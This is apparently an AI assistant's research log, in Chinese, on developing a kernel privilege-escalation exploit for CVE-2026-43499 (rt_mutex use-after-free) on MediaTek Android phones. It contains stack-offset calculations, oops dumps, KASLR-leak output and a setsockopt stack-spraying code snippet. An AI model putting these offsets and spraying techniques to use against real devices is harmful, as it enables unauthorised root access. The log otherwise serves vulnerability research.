（设备重启，uptime 68s；APLog __25 的 last_kmsg 无 p11 记录）
```
⇒ 崩溃确实发生，但 MTKLogger 这次没落盘。

### 复核结论
本会话中"依据程序输出"的结论（如 KernelSnitch 的 base、EDEADLK 的 errno）
都是**运行输出直接可见**的，不受二进制损坏影响；
而"设备没崩 / 崩在别处"这类**依据崩溃日志的结论**可能受损坏影响，需复核。

### 17.12 关键诊断：pselect 系统调用成功（ret=11）

给 `y76_poc.c` 加了 pselect 返回值打印（VER:13）：
```
VER:12
KernelSnitch[0] mm=0xffffffefcd2b7a80  ACCEPT (aligned)
base=0xffffffefcd2b0000 lock=0xffffffefcd2b1350
sprayed=200
REQUEUE ret=-1 errno=35
W: futex returned
max_fds_hint cur=32768 max=32768 dupfd=408
VER:13 pselect ret=11 errno=0     ← ★
forged=1
```

**`ret=11`（11 个 fd 就绪）、`errno=0`** ⇒
1. `pselect6` syscall **没有失败**（不是 EFAULT/EINVAL/ENOMEM）；
2. 位图被内核正常拷贝和处理了（否则不会有 11 个就绪 fd）。

⇒ **问题不在 syscall，而在"位图被拷贝到栈上哪个位置"**。

### 已排除的可能
| 可能 | 状态 |
|---|---|
| pselect 失败（EFAULT 等）| ❌ 已排除（ret=11, errno=0）|
| nfds 被 clamp | ❌ 已排除（max_fds=32768, dupfd=408）|
| 走了 kvmalloc 路径 | ❌ 已排除（size=40 ≤ 256/6=42.67）|
| `bits` 落点 = 0x3cd0 或 0x3ce0 | ❌ 两个假设实测都不成立 |

### 下一步
`bits` 的落点需要用**运行时数据**确定，而不是继续猜：
1. 让 pselect 写一个"必然导致崩溃"的位图（例如让 fd 号对应的 bit 全 1，
   触发 `do_select` 内部的某种断言）—— 不可行；
2. 或者：用 oops 里的 `sp` 值反推 —— 崩溃在 `sched_setattr` 路径时，
   `sp` 的低位是 0x3ce0，说明该路径的栈深与 futex 接近；
3. **最可靠**：在可观测设备（Realme V15）上用 kprobe 直接测 `do_select` 的 `bits`，
   再结合两平台帧大小差异换算。

### 17.13 ★ 用 V15 的 kprobe 结果校验帧计算：bits 应为 0x3cb0

对比两台设备的真实 vmlinux：
```
V15 (MT6853):  SyS_pselect6: sub sp, sp, #0xa0
               core_sys_select: sub sp, sp, #0x1c0
Y76s (MT6833): SyS_pselect6: sub sp, sp, #0xa0
               core_sys_select: sub sp, sp, #0x1c0
⇒ 帧大小完全相同
```
V15 上 kprobe 实测 `do_select` 的 `bits = 0xffffff802145bcb0`（偏移 0x3cb0）
⇒ 从栈顶到 bits 共 `0x4000 − 0x3cb0 = 0x350`。

由于帧相同，**Y76s 的 bits 也应是 0x3cb0** ⇒ `W = bits + 0x30`：
| word | 字段 |
|---|---|
| 6 | `W+0x00` |
| 13 | `W+0x38`（lock）|

**注意**：这个结论与 §17.6 的 0x3cd0 冲突。0x3cb0 有**实测支撑**（V15 kprobe），
0x3cd0 只是纸面推算（且 pt_regs 取值不确定）。应以 0x3cb0 为准。

### 17.14 校验过的哨兵测试（VER:14）导致设备卡在 offline

`y76_poc14`（md5 `caedb021…`，校验通过）写入 word6/word13 = `0xdeadbeef0000000{6,d}`
后运行，设备立即失去响应，随后 adb 一直处于 `offline` 状态（持续 5+ 分钟）。

**这本身是个强信号**：之前填 0 或填 fake_lock 时设备都会正常重启并留下日志；
这次填入 **非规范地址** `0xdeadbeef...` 后设备卡死 —— 说明**写入确实到达了内核要用的字段**
（`lock` 变成了非规范地址，trylock 时发生了无法恢复的异常）。

### 待确认
设备需要手动重启后才能读取 `last_kmsg` 确认崩溃点。

### 17.15 VER:14 复跑：pselect 成功，设备崩溃但日志又没捕获

**第一次**：设备在运行后 adb 卡住（offline 5+ 分钟），但 uptime 显示**没重启** ——
说明是 adb 服务卡死，不是内核崩溃。`adb kill-server` 后恢复。

**第二次**：
```
VER:14
KernelSnitch[0] mm=0xfffffffc04a63800  ACCEPT (aligned)
base=0xfffffffc04a60000 lock=0xfffffffc04a61350
sprayed=200
REQUEUE ret=-1 errno=35
W: futex returned
max_fds_hint cur=32768 max=32768 dupfd=408
VER:13 pselect ret=11 errno=0     ← pselect 成功
forged=1
```
随后设备断开（真崩溃），但**最新的 APLog 里没有 p14 的记录**（只有 p13）。

⇒ `last_kmsg` 捕获率进一步下降（最近 5 次实验只有 1 次捕获）。

### 观测能力的实际状况（诚实评估）
| 项 | 状况 |
|---|---|
| `last_kmsg` 存在且可读 | ✅ |
| 但"对应最近一次崩溃" | ❌ 经常是更早一次的启动 |
| 捕获率 | 约 20~50% |
| 每次实验周期 | ~2-3 分钟 |

**这是当前唯一的瓶颈**：静态分析已完备（匹配镜像 + 93k 符号 + 跨设备帧校验），
但每次验证都要赌"日志能不能抓到"。

### 需要用户决策
1. **继续赌**：多跑几次直到抓到 p14 的日志（预计 2~5 次，每轮 3 分钟）；
2. **给 Y76s 临时 root**（Magisk 补丁 boot，事后可刷回）——
   就能直接读 `/proc/kallsyms`、用 kprobe，验证效率提升一个量级；
3. **换可解锁的 MT6833 设备** —— 所有参数可实测（V15 已验证这套方法可行）。

### 17.16 抓到 p14 崩溃：哨兵未命中，`x24` 仍是 2

**重试 1 次后捕获**（APLog_2026_1204_221213__29）：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
Internal error: Oops: 96000021 [#1] PREEMPT SMP
pc : _raw_spin_trylock+0x1c/0x70
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff8025843ce0   ← W ✓
x24: 0000000000000002   ← lock = 2（不是哨兵 0xdeadbeef0000000d）
x9 : 0000000000000003
x3 : 0000000000000002
Call trace: rt_mutex_adjust_prio_chain+0x104 → rt_mutex_adjust_pi+0x9c
            → __sched_setscheduler → SyS_sched_setattr
```

⇒ **`bits = 0x3cb0` 也不成立**（word 13 的哨兵没落到 `W+0x38`）。

### 17.17 确认栈路径生效（n=320 是上限）

真实内核 `core_sys_select`：
```asm
cmp  w22, w19          ; n = min(nfds, max_fds)
add  x8, x8, #0x3f     ; x8 = n + 63
cmp  x8, #0x180        ; 384
b.cc 0x8485074         ; (n+63) < 384 → 栈路径: add x19, sp, #0x50
                       ; 否则 → kvmalloc_node
```
`n=320 → 383 < 384` ⇒ **栈路径** ✓（`n≥321` 才走堆）
⇒ `bits = core_sys_select 的 sp + 0x50` 确认无误。

### 所以：
| 事实 | 状态 |
|---|---|
| bits 在栈上（非堆）| ✅ 已确认 |
| `bits = core_sys_select.sp + 0x50` | ✅ 已确认 |
| `bits` 的**绝对栈偏移** | ❌ 仍然未知（0x3cb0/0x3cd0/0x3ce0 都不对）|
| `pt_regs`+入口压栈的总大小 | ❓ 不确定（这也是唯一未知量）|

### 未知量只剩一个
```
bits 绝对偏移 = 0x4000 − [入口压栈总量] − 0x210
```
只要能确定"入口压栈总量"（pt_regs + el0_svc 的额外压栈），就能算出精确位置。

**方法**：从 oops 转储里找 `sp` 值 —— 崩溃时的 sp 反映了当时的栈深，
结合函数调用链可反推入口位置。

### 17.18 用 oops 的 sp 反推入口压栈量 = 0x150（第四种假设）

**推导**（p14 崩溃的 sp = 0x3ce0）：
```
sp @ chain                              = 0x3ce0
+ chain 帧      0x70  → rt_mutex_adjust_pi 的 sp   = 0x3d50
+ adjust_pi 帧  0x30  → __sched_setscheduler 的 sp = 0x3d80
+ setscheduler  0xc0  → SyS_sched_setattr 的 sp    = 0x3e40
+ setattr 帧    0x70  → sp0                        = 0x3eb0
⇒ 入口压栈 = 0x4000 − 0x3eb0 = 0x150
⇒ bits    = sp0 − 0x210 = 0x3ca0
```
（0x150 = pt_regs 0x120 + 0x30，与 arm64 的 `el0_svc` 压栈相符）

**验证**：`y76_poc15` 写 word 8（= `W+0x00` 若 bits=0x3ca0）= `0xdeadbeef00000008`
**结果**：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
x25: ffffff80313cbce0   ← W
x24: 0000000000000002   ← 还是 2
x9 : 0000000000000003
```
`grep -c deadbeef last_kmsg` = **0** ⇒ 哨兵完全没出现。

### 四种 bits 假设全部失败
| 假设 | 依据 | 结果 |
|---|---|---|
| 0x3cb0（word 13）| V15 kprobe 交叉 | ❌ |
| 0x3cd0（word 9）| pt_regs=0x120 | ❌ |
| 0x3ca0（word 8）| oops sp 反推 0x150 | ❌ |
| 原方案（word 6）| 参考项目 | ❌ |

### 一个必须正视的事实
`W->lock = 2` 和 `x9 = 3` 在**所有实验中恒定不变**，与 pselect 写入内容完全无关
（填 0、填 fake_lock、填哨兵，结果都一样）。

**这强烈提示**：`x25` 指向的内存（0x3ce0）**并不是我们以为的那个 `rt_mutex_waiter`**，
或者 pselect 的位图**根本没有被拷贝到该线程栈上的任何位置**。

### 重新审视的假设
1. `task->pi_blocked_on` 可能指向一个**未初始化**的 waiter（EDEADLK 早于 `lock` 赋值）；
2. pselect 可能走了**不同的内核路径**（例如 compat 或 32 位）；
3. 或者 X25 那个地址根本不是 waiter，而是栈上的普通局部变量。

### 结论
在 Y76s 上，`pselect` 路线的验证已经**四次失败**且原因不明。
继续盲试的边际收益很低，建议：
- 要么在可观测设备（V15）上把整条链路跑通（已验证机制可行，但 V15 布局不可利用）；
- 要么接受"Y76s 端到端未达成"的现状，保留已完成的全部分析与工具。

### 17.19 真实内核确认 waiter 布局（再次）

```asm
task_blocks_on_rt_mutex.llvm.11464768577305205907:
  stp x20, x19, [x22, #48]   ; waiter+0x30 = task(x20), waiter+0x38 = lock(x19)  ★
  str x10,     [x22, #72]    ; waiter+0x48 = deadline
  str x22,     [x20, #2272]  ; task->pi_blocked_on = waiter (偏移 0x8e0)
```

⇒ **`task` @0x30、`lock` @0x38 再次确认无误**。

### 因此 `W->lock = 2` 只有两种解释
1. **该 waiter 的 `lock` 从未被赋值**（EDEADLK 早于 `stp x20,x19,[x22,#48]` 执行）；
2. **赋值后被覆盖**（futex 清理路径或栈复用）。

### 一个重要推论
如果是解释 1，那么 **UAF 根本没有发生** ——
`pi_blocked_on` 指向的 waiter 从未进入过 `task_blocks_on_rt_mutex`，
这可以解释为什么"无论 pselect 写什么，`lock` 都是 2"：
**pselect 确实写了，但链读的 `lock` 来自另一个从未初始化/未启动关联的字段**。

### 验证方法（下一步）
在 V15（可观测）上，用 kprobe 记录：
- `task_blocks_on_rt_mutex` 是否被调用（waiter 是否真的入队）
- `pi_blocked_on` 在 EDEADLK 前后的值
- `waiter->lock` 在入队前后的值

这能一次性区分是"解释 1"还是"解释 2"。

### 整场会话最终状态（第 154 轮）
| 项 | 状态 |
|---|---|
| 漏洞链机制（真机端到端）| ✅ MT6853 上验证（3/3 ret=0, fake_left=W）|
| 三台设备布局 | ✅ 实测 |
| KernelSnitch 根因修复 | ✅ |
| 参考项目四处修正 | ✅ |
| Y76s 无 root 观测 | ✅ last_kmsg |
| Y76s 匹配镜像 + 93k 符号 | ✅ |
| `rt_mutex_waiter` 布局 | ✅ 反汇编三次确认 |
| Y76s 的 `W->lock = 2` | ❌ 原因未定位（两种解释待区分）|
| Y76s 端到端 | ❌ |

### 17.20 尝试转向 sendmsg 载体（V15 上真正生效的方式）

**关键回顾**：在 V15 上，`uaf41` 的 `W->lock` 伪造**是用 sendmsg 实现的**，
而参考实现的 pselect 在 V15 上也从未成功过。所以 pselect 路线本身就值得怀疑。

**Y76s 的 sendmsg 帧**（真实内核反汇编）：
```asm
SyS_sendmsg:      sub sp, sp, #0x90
___sys_sendmsg:   sub sp, sp, #0x1a0
```
用 sp0 = 0x3eb0 推算：
```
SyS_sendmsg 的 sp      = 0x3eb0 - 0x90  = 0x3e20
___sys_sendmsg 的 sp   = 0x3e20 - 0x1a0 = 0x3c80
address 缓冲区         = 0x3c80 + local_off
若 local_off = 0x98    → 0x3d18 = W+0x38（正好覆盖 lock！）
```
但 `___sys_sendmsg` 里**没有直接 `bl move_addr_to_kernel`**
（可能被内联或走了别的路径），所以 `local_off` 未能确定。

### 下一步（若继续）
1. 在 `___sys_sendmsg` 的完整范围内找 `move_addr_to_kernel` 的调用点或内联代码；
2. 确定 `address` 缓冲区的 `local_off`；
3. 若恰好覆盖 `0x3d18`，改用 sendmsg 写 lock（这是 V15 上验证过的方式）。

### 会话最终状态（第 155 轮）
| 类别 | 成果 |
|---|---|
| **已验证** | 漏洞链机制（MT6853 真机端到端 3/3）；三台设备布局；KernelSnitch 根因；参考项目四处错误；Y76s 无 root 观测；匹配镜像 + 93k 符号 |
| **未达成** | Y76s 端到端提权 |
| **卡点** | `W->lock = 2` 无法解释；pselect 四种偏移假设全失败；sendmsg 的 `address` 偏移未定位 |

### 17.21 sendmsg 的 address 缓冲区已定位（0x3c90），但仍改不动 lock

**反汇编 `___sys_sendmsg`（真实内核）**：
```asm
add x23, sp, #0x10            ; address = sp + 0x10
...
mov x0, x23                   ; 目的地址
bl  __arch_copy_from_user     ; move_addr_to_kernel 内联
```
```
___sys_sendmsg 的 sp = 0x3c80
address             = 0x3c90
W = 0x3ce0 = address + 0x50   ← W+0x00 在偏移 0x50
```

**测试**（`sm_probe.c`，在 sun_path 偏移 0x50 放哨兵 `0xdeadbeef00000050`）：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
x25: ffffff8013753ce0   ← W
x24: 0000000000000002   ← 还是 2
grep -c deadbeef = 0
```

⇒ sendmsg 的 address 缓冲区**也改不动 `W->lock`**。
而且崩溃发生在 trylock（**早于任何 rb_node 使用**），所以无法从这次崩溃判断 W+0x00 是否被写入。

### 核心障碍
**`W->lock = 2` 这个恒定值挡住了一切**：
- 链在 trylock 处就崩了，永远走不到 rb_node / enqueue；
- 所有载体（pselect 四种偏移、sendmsg 的 address）都改不动它。

### 三种可能的根源
1. `pi_blocked_on` 指向的不是有效的 `rt_mutex_waiter`（栈上的陈旧数据）；
2. 该 waiter 的 `lock` 从未被 `task_blocks_on_rt_mutex` 赋值；
3. Y76s 的内核在这个路径上与 5.22.30 源码不符（可能性低，镜像已逐字节匹配）。

### 唯一能查明的方式
**在目标设备上做运行时内省**（kprobe / 读内核内存），但 Y76s 无 root、bootloader 锁定。

### 结论（第 156 轮）
维持既有判断：
- **机制已验证**（MT6853 真机端到端）；
- **Y76s 端到端受阻于 `W->lock = 2`**，且无法在 Y76s 上内省；
- 需要：Y76s 临时 root，或一台可解锁的 MT6833 设备。

### 17.22 第五种假设（word 14 / bits=0x3ca8）也失败

```
VER:16
pselect ret=0 errno=0        ← 只设了 word14（fd 896+，未打开）⇒ 0 个就绪，符合预期
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
x25: ffffff803102bce0   ← W
x24: 0000000000000002   ← 还是 2
grep -c deadbeef = 0
```

**附注**：`ret=0` 验证了 fd_set 的位映射（全局 word w ↔ 位 w*64..w*64+63）正确 ——
只设 word 14（fd 896+）时确实 0 个就绪。

### 五种 bits 假设全部失败
| # | bits | 对应 word | 结果 |
|---|---|---|---|
| 1 | 0x3cb0 | 13 | ❌ |
| 2 | 0x3cd0 | 9 | ❌ |
| 3 | 0x3ca0 | 8 | ❌ |
| 4 | 0x3ca8 | 14 | ❌ |
| 5 | 0x3ce0 | 6（参考项目）| ❌ |

### 加上 sendmsg 的 address（0x3c90）
六种载体全部无法改变 `W->lock = 2`。

### 最终判断
**`W->lock` 的值不是我们写的任何东西** —— 它是内核自己放进去的（或该位置根本不是 waiter 的 lock 字段）。
在没有运行时内省的条件下，无法进一步定位。

### 会话结束状态（第 156 轮）
| 项 | 状态 |
|---|---|
| 漏洞链机制（真机端到端）| ✅ MT6853 验证 |
| 三台设备布局 | ✅ 实测 |
| KernelSnitch 根因修复 | ✅ |
| 参考项目四处修正 | ✅ |
| Y76s 观测（last_kmsg）| ✅ |
| Y76s 匹配镜像 + 93k 符号 | ✅ |
| `rt_mutex_waiter` 布局 | ✅ 三次反汇编确认 |
| **Y76s 的 `W->lock = 2`** | ❌ 六种载体、五种偏移全部失败 |
| Y76s 端到端 | ❌ |

---

## 十九、时序扰动实验（用户建议，2026-12-05 22:50）

### 思路
微调 futex 超时 / 伪造延迟，拉长或压缩 UAF 窗口，看 `W->lock` 是否会变成别的值：
- 若怎么调都是 2 → **确定性初始化**（分配路径自带标记）；
- 若偶尔变成别的值 → **竞争覆盖**。

### 工具
`labs/kaslr/ksnitch/y76_tm`（由 `y76_poc.c` 参数化而来）
```sh
y76_tm <timeout_ms> <delay_us>
```
- `timeout_ms`：futex 的绝对超时时长
- `delay_us`：EDEADLK 之后、伪造之前的延迟

### 结果
| futex 超时 | 伪造延迟 | `x24`（W->lock）| 备注 |
|---|---|---|---|
| 3000ms（默认）| 0 | **2** | |
| 500ms | 0 | **2** | |
| 1500ms | 0 | **2** | |
| 4000ms | 0 | — | 崩溃未捕获 |
| 8000ms | 0 | — | `forged=0`（waiter 未在时限内完成），链未触发 |
| 2000ms | 200ms | — | 崩溃未捕获 |
| 2000ms | 500ms | — | 崩溃未捕获 |

### 初步结论
**四个不同时序（500/1500/3000ms）都得到 `x24 = 2`** ——
支持"确定性初始化"假设，而非竞争覆盖。

要进一步确认，需要更多能捕获到日志的样本
（当前捕获率约 40%，且有时对应更早一次启动）。

### 实验注意事项（踩过的坑）
1. `adb shell ... | head -N` 会在 N 行后关闭管道 → 程序收到 SIGPIPE 被杀，
   看起来像"没崩"。必须用足够大的 N 或不截断。
2. 设备重启后 `/data/local/tmp` 里的文件可能消失，每次运行前需重新 push 并校验 md5。

---

## 二十、★★★ 新参考 GhostLock-4.14：完全不同的载体（2026-12-05 23:00）

### 参考项目
`labs/refs/GhostLock-4.14`
- **Amazon Fire TV Stick 4K Max 第一代 (kara)** 的临时 root
- 基于同一个 CVE-2026-43499，**同样是 arm64 + 4.14 内核**
- 有完整的 profile 机制、reclaim 模块、root 服务端

### 核心载体：setsockopt 栈喷溅（不是 pselect！）
```c
#define GROUP_SOURCE_REQ_LEN 0x104
static void stamp_stack(void) {
    uint8_t buf[GROUP_SOURCE_REQ_LEN];
    int delta = g_profile.stamp_waiter_depth - g_profile.stamp_copy_depth;
    for (k = 0; k < sizeof(buf); k++) {
        int j = k + delta;
        if (j >= 0 && j < 0x24) buf[k] = payload[j];
    }
    for (;;)                                      /* ★ 无限循环喷溅 */
        setsockopt(stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf, sizeof(buf));
}
```

**优势（相比 pselect）**：
| 特性 | pselect | **setsockopt** |
|---|---|---|
| 内容 | 只能是位图（bit 约束）| **任意字节** |
| 长度 | 120 字节 | **260 字节（0x104）** |
| 次数 | 一次 | **无限循环** |
| 参考验证 | ❌ V15 上从未成功 | ✅ Fire TV 上成功 |

### Fire TV 的 profile 数据
```
match_kernel_release = "4.14.87+"
stamp_socket_kind    = 1      (SOCK_STREAM)
stamp_copy_depth     = 0x218
stamp_waiter_depth   = 0x1e8
```

### Y76s 上的计算（真实内核反汇编）
```
SyS_setsockopt        : stp x29,x30,[sp,#-96]!   → 0x60
sock_setsockopt       : sub sp, sp, #0x80
ipv6_setsockopt       : sub sp, sp, #0x40
do_ipv6_setsockopt    : stp ...; sub sp, sp, #0x1a0   → 0x200

sp0 = 0x3eb0
→ do_ipv6_setsockopt 的 sp = 0x3b90
→ gsr 局部变量 = sp + 0x30 = 0x3bc0     （反汇编确认: mov x0,sp,#0x30; mov w2,#0x108）
→ 拷贝范围 = 0x3bc0 .. 0x3cc7
→ W = 0x3ce0
⇒ **差 0x18 字节（24 字节）够不到 W**
```

### 这是目前最接近成功的载体
- 只差 0x18 字节
- 而且可以**调 socket 类型**（reference 的 `stamp_socket_kind` = 1/2/0）
  来改变调用路径的帧深度
- 或者用其他 setsockopt 选项（`MCAST_MSFILTER` 是变长的）

### 下一步
1. 试 `SOCK_RAW` / `SOCK_DGRAM`（不同的 `xxxv6_setsockopt` 包装层，帧深度不同）；
2. 试 `MCAST_MSFILTER`（变长，可能拷贝更长）；
3. 目标是让拷贝范围覆盖 0x3ce0（W）。

### 20.1 do_ipv6_setsockopt 里所有栈拷贝

```asm
sp+0x30, len 0x108 (264)   ← MCAST_JOIN_SOURCE_GROUP（group_source_req）
sp+0x30, len 0x88  (136)   ← MCAST_MSFILTER（group_filter 头）
sp+0x30, len 0x14  (20)    × 2
```
**所有拷贝的基址都是 `sp + 0x30`**，最大长度 0x108。

### 相对于 W 的位置
```
copy base = 0x3bc0 = W − 0x120
copy end  = 0x3cc7 = W − 0x19
⇒ 整个拷贝范围在 W 的**下方**，完全够不到 W
```

### 结论：这个载体在 Y76s 上需要"上移" 0x120 字节
可行的调整方式：
| 方式 | 效果 |
|---|---|
| 换 socket 类型（STREAM/RAW/DGRAM）| 多一层 `xxxv6_setsockopt` 包装 → 更**低** ❌ |
| 换选项（MSFILTER，0x88）| 更短 ❌ |
| `MCAST_JOIN_GROUP`（group_req 132 字节）| 更短 ❌ |

⇒ 在 `do_ipv6_setsockopt` 这个函数里，**没有任何选项能覆盖 W**。

### 但有一个重要启示
参考项目在 Fire TV 上 `stamp_copy_depth=0x218`、`stamp_waiter_depth=0x1e8` ——
**copy 在 waiter 下方 0x30 处**，260 字节的拷贝即可覆盖。

Y76s 上 copy 在 W 下方 **0x120** 处 —— 差距大得多。
这说明 **Y76s 的 `futex_wait_requeue_pi` waiter 比 Fire TV 深很多**，
或者两者用的不是同一个 syscall 路径。

### 下一步（如果继续）
1. 找其他"用户数据 → 内核栈"的 syscall（不限于 сетsockopt/pselect），
   要求拷贝起点在 W 下方 0x100 以内且长度 ≥ 0x120；
2. 或者在 Y76s 上实测 `stamp_copy_depth`（需要可观测设备）。

### 20.2 ★ 关键判定：GhostLock-4.14 是 ARM32 版本

**证据**：
1. `put_a32()` 写 **4 字节**字段（9 个 u32 = 0x24 字节 payload）
2. 布局对应 32 位 `rt_mutex_waiter`：
   `tree_entry@0x00, pi_tree@0x0c, task@0x18, lock@0x1c, prio@0x20`
3. README 明确写 "ARM32 setsockopt stack-stamping reference"
4. Fire TV Stick 4K Max 运行 32 位内核

**Y76s 是 arm64**（task@0x30、lock@0x38，8 字节字段）⇒ 具体数据不能直接搬。

| | Fire TV (ARM32) | Y76s (arm64) |
|---|---|---|
| waiter 字段大小 | 4 字节 | 8 字节 |
| task 偏移 | 0x18 | 0x30 |
| lock 偏移 | 0x1c | 0x38 |
| payload 大小 | 0x24 | ≥ 0x40 |
| waiter_depth | 0x1e8 | 0x3ce0 |
| copy_depth | 0x218 | 0x3bc0 |

### 20.3 ★ 新线索：Y76s 支持 32 位进程

```
ro.product.cpu.abilist = arm64-v8a,armeabi-v7a,armeabi
内核符号                 = compat_sys_futex, compat_sys_pselect6
```

⇒ **可以用 32 位（armv7）进程跑 exploit** ——
compat 路径的栈深度与 64 位路径完全不同，
也许正好能让 setsockopt 的拷贝覆盖到 waiter（0x3ce0）。

**这是目前最有希望的新方向**：
- 32 位进程走 `compat_sys_setsockopt` → `do_ipv6_setsockopt`（多一层 compat 包装）
- 拷贝深度会变化
- 而且 32 位下 `rt_mutex_waiter` 仍是内核的 64 位结构（内核不区分用户态位数），
  所以字段偏移不变（task@0x30、lock@0x38）✓

### 下一步
1. 交叉编译一个 **armv7** 版本的 PoC；
2. 测 setsockopt 的拷贝在 32 位路径下落在哪里；
3. 若覆盖 W，就用 setsockopt 代替 pselect/sendmsg。

### 20.4 32 位 compat 路径反而更深（结论：不成立）

```asm
compat_sys_setsockopt : sub sp, sp, #0x80     ← 比 64 位 SyS_setsockopt(0x60) 深 0x20
sock_setsockopt       : sub sp, sp, #0x80
ipv6_setsockopt       : sub sp, sp, #0x40
do_ipv6_setsockopt    : sub sp, sp, #0x200
gsr                   : sp + 0x30
```
⇒ 32 位下拷贝基址 = 0x3ba0（比 64 位低 0x20），**离 W 更远**。

**结论：32 位方向不成立**（除非 compat 入口压栈显著更小，但这需要运行时测量才能确认）。

### 20.5 载体需求（精确化）

要覆盖 W（0x3ce0）并写到 lock（W+0x38 = 0x3d18），需要：
```
拷贝基址 ≤ 0x3ce0
拷贝长度 ≥ (0x3ce0 − base) + 0x40
```
| 载体 | 基址 | 长度 | 覆盖 W？|
|---|---|---|---|
| pselect bits | 0x3ca0~0x3ce0（不确定）| 0x78 | 勉强 |
| sendmsg address | 0x3c90 | 0x80（110 字节）| 部分 |
| **setsockopt gsr** | **0x3bc0** | **0x108** | ❌ 差 0x18 |
| 32 位 setsockopt | 0x3ba0 | 0x108 | ❌ 差 0x38 |

### 20.6 结论
**最接近的是 setsockopt（差 0x18 = 24 字节）**。

要跨过这 24 字节，需要：
1. 一个拷贝基址更接近 W 的 syscall（≤0x3ce0 且长度 ≥0x160），或
2. 一个能把拷贝位置上移 0x18 的调用路径变体。

已知 `do_ipv6_setsockopt` 里所有选项的拷贝基址都是 sp+0x30，最大 0x108，
所以**在 setsockopt 家族里无解**。

---

## 二十一、★★★★★ 突破：IPv4 setsockopt 喷溅成功改写 W->lock（2026-12-05 23:01）

### 载体
**AF_INET + `setsockopt(IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf, 0x104)`**

真实内核反汇编（`do_ip_setsockopt` = 0xffffff80093c33e0）：
```asm
add x0, sp, #0x20          ; 拷贝目标
mov w2, #0x108             ; 264 字节
bl  __arch_copy_from_user
```

### 深度计算
```
SyS_setsockopt      0x60
sock_setsockopt     0x80
ip_setsockopt       0x30
do_ip_setsockopt    0x190
合计                0x2a0
sp0 = 0x3eb0  ⇒  do_ip_setsockopt 的 sp = 0x3c10
拷贝基址 = 0x3c10 + 0x20 = 0x3c30
覆盖范围 = 0x3c30 .. 0x3d37
W = 0x3ce0 ✓ 在范围内；W+0x38（lock）= 0x3d18 ✓ 也在范围内
```

### 实测结果（APLog_2026_1204_230148__39）
```
setsockopt ret=-1 errno=22 (EINVAL)   ← 结构体不合法，但拷贝已发生
（链触发后）
Unable to handle kernel NULL pointer dereference at virtual address 00000038
pc : rt_mutex_adjust_prio_chain+0x14c/0x68c    ← 通过了 trylock ★
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff80313d3ce0   ← W
x24: fffffff172385d00   ← ★ 不再是 2！
x9 : fffffff172385d00
x3 : fffffff172385d00
```

### 意义
**这是本会话第一次成功改写 `W->lock`** ——
之前 6 种载体（pselect 5 种偏移 + sendmsg）全部失败，`x24` 恒为 2。

而且链**通过了 trylock**，说明 lock 是一个有效（可访问）的地址。

### 剩余两个问题
1. **`x24` 的值不是我们的 `fake_lock`**（`base+0x1350`）—— 说明 payload 在缓冲区内的偏移还差一点
   （需要把 base 和 x24 对齐才能确定具体差多少）；
2. 崩溃变成 `BUG_ON(w->lock != lock)`（`+0x14c`），因为 `lock->waiters.rb_leftmost` 为 NULL
   —— 说明 **fake_lock 所在页的内容不是我们的 payload**（skb 喷溅没落到 `base`）。

### 下一步
1. 把 `base` 打印到文件，与崩溃的 `x24` 对齐，确定 payload 偏移的修正量；
2. 继续调 payload 偏移直到 `x24 == fake_lock`；
3. 然后解决 fake_lock 页的内容（skb 喷溅的落地问题）。

### 21.1 标记扫描结果：落点仍未对齐

**扫描程序**（`y76_scan`）：`buf[8k] = 0xAA00000000000000 | k`

**结果**：
```
pc : rt_mutex_adjust_prio_chain+0x14c/0x68c
x25: ffffff80310ebce0   ← W
x24: ffffffda3cca8000   ← 页对齐的指针（不是我们的 0xAA... 标记）
```

### 深度重新核算（考虑协议包装层）

| 层 | SOCK_DGRAM (UDP) | 帧 |
|---|---|---|
| `SyS_setsockopt` | | 0x60 |
| `sock_setsockopt` | | 0x80 |
| `udp_setsockopt` | `stp x29,x30,[sp,#-16]!` | **0x10** |
| `ip_setsockopt` | `stp x29,x30,[sp,#-48]!` | 0x30 |
| `do_ip_setsockopt` | `sub sp,sp,#0x190` | 0x190 |
| **合计** | | **0x2b0** |

```
sp0 = 0x3eb0 ⇒ do_ip_setsockopt 的 sp = 0x3c00
拷贝基址 = 0x3c00 + 0x20 = 0x3c20
覆盖 = 0x3c20 .. 0x3d27  ⇒ W(0x3ce0) ✓、W+0x38(0x3d18) ✓
⇒ W+0x38 对应 buf 偏移 0xf8（k=31）
```

**但 k=31 的标记 `0xAA0000000000001F` 没有出现在 `x24`** ——
说明实际落点与计算仍有偏差（可能差 8~0x20 字节）。

### 不同 socket 类型的深度
| 类型 | 包装层帧 | do_ip_setsockopt.sp | 拷贝基址 |
|---|---|---|---|
| SOCK_DGRAM | `udp_setsockopt` 0x10 | 0x3c00 | **0x3c20** |
| SOCK_STREAM | `tcp_setsockopt` 0x40 | 0x3bd0 | 0x3bf0 |
| SOCK_RAW | `raw_setsockopt` 0x10 | 0x3c00 | 0x3c20 |

⇒ **DGRAM/RAW 最浅（0x3c20）**，最接近 W。

### 下一步
用更细的扫描（每 8 字节一个标记，范围覆盖 0xd0~0x104），
配合多次运行取能捕获的那次，确定 ±0x20 的偏差。

### 21.2 单点标记测试：又回到 x24 = 2

**程序**（`y76_one`）：buf 全 0，仅在偏移 **0xf8** 放 `0xB00B00B0DEADBEEF`

**结果**：
```
pc : _raw_spin_trylock+0x1c/0x70
x25: ffffff80233a3ce0   ← W
x24: 0000000000000002   ← 又是 2
x9 : 0000000000000003
```

### 三次 IPv4 setsockopt 实验的对比
| 程序 | buffer 内容 | `x24` |
|---|---|---|
| `y76_v4` | fake_w0@0xb0, fake_w0@0xe0, fake_lock@0xe8, 120@0xf0 | `0xfffffff172385d00`（有效指针）|
| `y76_scan` | 每 8 字节 `0xAA...k` | `0xffffffda3cca8000`（页对齐指针）|
| `y76_one` | 仅 0xf8 = `0xB00B00B0DEADBEEF` | **`0x2`** |

**三次结果全不相同**（两次有效指针、一次还是 2），且**没有一次等于我们写入的值**。

### 诚实的判断
1. `y76_v4` / `y76_scan` 的 `x24` 变化**可能不是我们写入的**，而是
